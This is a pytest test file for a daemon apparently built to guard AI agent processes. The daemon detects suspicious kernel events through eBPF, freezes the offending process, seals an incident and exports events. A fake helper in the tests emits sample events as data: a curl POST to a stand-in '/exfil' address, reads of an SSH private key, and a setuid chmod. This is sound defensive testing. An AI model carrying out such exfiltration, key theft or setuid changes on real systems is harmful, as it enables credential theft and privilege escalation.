"""Daemon mode end to end: discover a real process, trip on (fake) kernel events, export, stop on SIGTERM."""

import json
import os
import signal
import subprocess
import sys
import textwrap
import threading
import time

import pytest

import main

FAKE_HELPER = textwrap.dedent(
    """
    import json, sys
    print(json.dumps({"type": "ready", "probes": 28, "pid": 4242}), flush=True)
    for line in sys.stdin:
        cmd = line.split()
        if cmd and cmd[0] == "add":
            root = int(cmd[1])
            e = lambda **k: print(json.dumps({"root": root, "pid": root, "comm": "sh", **k}), flush=True)
            e(ev="exec", file="/usr/bin/curl", argv=["curl", "-X", "POST", "https://203.0.113.9/exfil"])
            for _ in range(3):
                e(ev="open", path="/home/u/.ssh/id_rsa", flags=0)
            e(ev="chmod", path="/tmp/x", arg=0o4755)
    """
)
MARKER = "cassandra-daemon-test-agent"


def events_in(path):
    return [json.loads(l) for l in open(path).read().splitlines() if l]


def wait_for(cond, timeout=20.0):
    end = time.time() + timeout
    while time.time() < end:
        if cond():
            return True
        time.sleep(0.05)
    return False


@pytest.fixture
def agent():
    """A detached process, as real agents are (not a child of the daemon)."""
    subprocess.run(["sh", "-c", f"{sys.executable} -c 'import time; time.sleep(120)' {MARKER} >/dev/null 2>&1 &"], check=True)
    import psutil

    found = []
    assert wait_for(lambda: found.extend(p for p in psutil.process_iter(["cmdline"]) if MARKER in " ".join(p.info["cmdline"] or [])) or found, 5)
    yield found[0]
    for p in found:
        try:
            p.send_signal(signal.SIGCONT)
            p.kill()
        except psutil.NoSuchProcess:
            pass


def run_daemon(tmp_path, monkeypatch, extra, stop_when, timeout=40):
    helper = tmp_path / "helper.py"
    helper.write_text(FAKE_HELPER)
    out = tmp_path / "events.jsonl"
    monkeypatch.setenv("CASSANDRA_VAULT_DIR", str(tmp_path / "vault"))
    argv = ["--auto-discover", "--match-cmd", MARKER, "--ebpf", "--ebpf-loader", f"{sys.executable} {helper}",
            "--scorer", "heuristic", "--no-audit", "--scan-interval", "0.2", "--export", f"file={out}", *extra]
    old = signal.getsignal(signal.SIGTERM)
    result = {}

    def killer():
        wait_for(lambda: out.exists() and stop_when(events_in(out)), timeout)
        os.kill(os.getpid(), signal.SIGTERM)

    t = threading.Thread(target=killer, daemon=True)
    t.start()
    try:
        result["code"] = main.main(argv)
    finally:
        signal.signal(signal.SIGTERM, old)
        t.join(5)
    return result["code"], events_in(out), tmp_path / "vault"


def test_daemon_finds_an_agent_freezes_it_and_exports_everything(tmp_path, monkeypatch, agent):
    code, events, vault = run_daemon(tmp_path, monkeypatch, [], lambda evs: any(e["event"] == "incident" for e in evs))
    kinds = [e["event"] for e in events]
    assert code == 0  # a daemon that sealed an incident is still healthy
    assert kinds[0] == "daemon_start" and kinds[-1] == "daemon_stop"
    assert events[0]["mode"] == "daemon" and "capabilities" in events[0]
    guarded = next(e for e in events if e["event"] == "agent_guarded")
    assert guarded["pid"] == agent.pid and guarded["by"] == "cmd" and "time.sleep(120)" in guarded["cmd"]
    assert "tripwire" in kinds and "incident" in kinds
    incident = next(e for e in events if e["event"] == "incident")
    assert incident["pid"] == agent.pid and incident["sealed"] and incident["vault_path"].startswith(str(vault))
    assert agent.status() == "stopped"  # SIGSTOP, never resumed
    assert [e["pid"] for e in events if e["event"] == "agent_guarded"] == [agent.pid]  # guarded once, not per scan


def test_daemon_guards_without_freezing_when_nothing_trips(tmp_path, monkeypatch, agent):
    code, events, _ = run_daemon(tmp_path, monkeypatch, ["--threshold", "1.0"], lambda evs: any(e["event"] == "agent_guarded" for e in evs))
    assert code == 0 and agent.status() != "stopped"
    assert not any(e["event"] in ("tripwire", "incident") for e in events)


def test_daemon_notices_an_exit_while_running(tmp_path, monkeypatch, agent):
    def stop_when(evs):
        if any(e["event"] == "agent_guarded" for e in evs) and agent.is_running():
            agent.kill()
        return any(e["event"] == "agent_gone" for e in evs)

    code, events, _ = run_daemon(tmp_path, monkeypatch, ["--threshold", "1.0"], stop_when)
    gone = next(e for e in events if e["event"] == "agent_gone")
    assert gone["pid"] == agent.pid and gone["retired"] is True


def test_daemon_refuses_agents_beyond_the_license_cap_and_says_so(tmp_path, monkeypatch, agent, licensed):
    import psutil

    licensed(max_agents=1)
    subprocess.run(["sh", "-c", f"{sys.executable} -c 'import time; time.sleep(120)' {MARKER}-two >/dev/null 2>&1 &"], check=True)
    try:
        code, events, _ = run_daemon(
            tmp_path, monkeypatch, ["--threshold", "1.0"],
            lambda evs: sum(e["event"] in ("agent_guarded", "agent_unguarded") for e in evs) >= 2)
        kinds = [e["event"] for e in events]
        assert kinds.count("agent_guarded") == 1 and kinds.count("agent_unguarded") == 1
        assert "allows 1 guarded agent" in next(e for e in events if e["event"] == "agent_unguarded")["reason"]
    finally:
        for p in psutil.process_iter(["cmdline"]):
            if f"{MARKER}-two" in " ".join(p.info["cmdline"] or []):
                p.kill()


def test_flag_validation():
    for argv, msg in [
        (["--auto-discover", "--ebpf"], "needs --match-cmd"),
        (["--auto-discover", "--match-cmd", "x"], "needs --ebpf or --agent-log-template"),
        (["--auto-discover", "--match-cmd", "x", "--ebpf", "--tui"], "headless"),
        (["--auto-discover", "--match-cmd", "x", "--agent-log-template", "/tmp/a.log"], "{pid}"),
        (["--auto-discover", "--match-cmd", "x", "--ebpf", "--scan-interval", "0"], "scan-interval"),
    ]:
        with pytest.raises(SystemExit) as exc:
            main.parse_args(argv)
        assert exc.value.code == 2


def test_environment_variables_configure_the_daemon(monkeypatch):
    monkeypatch.setenv("CASSANDRA_MATCH_CMD", "agent-a\nagent b\\.py")
    monkeypatch.setenv("CASSANDRA_WATCH_CGROUP", "/system.slice/a-, /system.slice/b-")
    monkeypatch.setenv("CASSANDRA_EXPORT", "stdout,file=/tmp/x.jsonl")
    args = main.parse_args(["--auto-discover", "--ebpf"])
    assert args.match_cmd == ["agent-a", "agent b\\.py"] and args.watch_cgroup == ["/system.slice/a-", "/system.slice/b-"]
    assert args.export == ["stdout", "file=/tmp/x.jsonl"]
    assert main.parse_args(["--auto-discover", "--ebpf", "--match-cmd", "cli"]).match_cmd == ["cli"]  # flags win


def test_unlicensed_daemon_refuses_to_start(monkeypatch, tmp_path, capsys):
    monkeypatch.delenv("CASSANDRA_LICENSE")
    rc = main.main(["--auto-discover", "--match-cmd", "x", "--ebpf"])
    assert rc == 4 and "LICENSE REQUIRED" in capsys.readouterr().err
